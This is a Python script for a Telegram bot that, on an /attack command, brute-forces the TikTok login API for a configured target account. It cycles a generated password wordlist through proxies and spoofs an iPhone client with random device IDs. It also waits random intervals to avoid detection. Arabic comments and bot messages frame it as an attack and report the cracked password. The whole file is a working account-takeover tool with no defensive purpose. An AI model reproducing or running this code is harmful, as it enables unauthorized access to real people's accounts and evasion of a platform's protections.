import asyncio, aiohttp, config, generator, random
from telegram.ext import Application, CommandHandler

async def attempt_login(session, password):
    url = "https://api16-core-c-useast1a.tiktokv.com/passport/user/login/"
    
    # محاكاة دقيقة للجهاز والبيئة التي ظهرت بالصور
    headers = {
        "User-Agent": "TikTok 14.1.0 (iPhone; iOS 13.3; iPhone8,2)",
        "X-Argus-Status": "version=1",
        "Content-Type": "application/x-www-form-urlencoded"
    }
    
    data = {
        "username": config.TARGET_USER,
        "password": password,
        "device_id": str(random.randint(7000000000, 7999999999)),
        "idfa": "00000000-0000-0000-0000-000000000000"
    }

    try:
        async with session.post(url, data=data, headers=headers, proxy=config.PROXY_URL, timeout=12) as response:
            res = await response.json()
            msg = res.get("message", "").lower()
            
            if "success" in msg: return "SUCCESS"
            if "captcha" in msg or "too many" in msg: return "BLOCKED"
    except:
        return "ERROR"
    return "FAIL"

async def start_brute(update, context):
    if update.message.from_user.id != config.ADMIN_ID: return
    
    passwords = generator.generate_wordlist()
    await update.message.reply_text(f"🚀 تم تجهيز {len(passwords)} كلمة سر ذكية.\n⚔️ جاري الهجوم من مومباي...")

    async with aiohttp.ClientSession() as session:
        for pwd in passwords:
            result = await attempt_login(session, pwd)
            
            if result == "SUCCESS":
                await update.message.reply_text(f"🎯 تم الاختراق! كلمة السر: {pwd}")
                return
            elif result == "BLOCKED":
                await update.message.reply_text("🛑 الحماية كشفت البروكسي! نحتاج واحد جديد من spys.one.")
                break
            
            # انتظار عشوائي لمنع اكتشاف البوت
            await asyncio.sleep(random.uniform(5, 10))

def main():
    app = Application.builder().token(config.API_TOKEN).build()
    app.add_handler(CommandHandler("attack", start_brute))
    print("The Beast is Live...")
    app.run_polling()

if __name__ == '__main__':
    main()
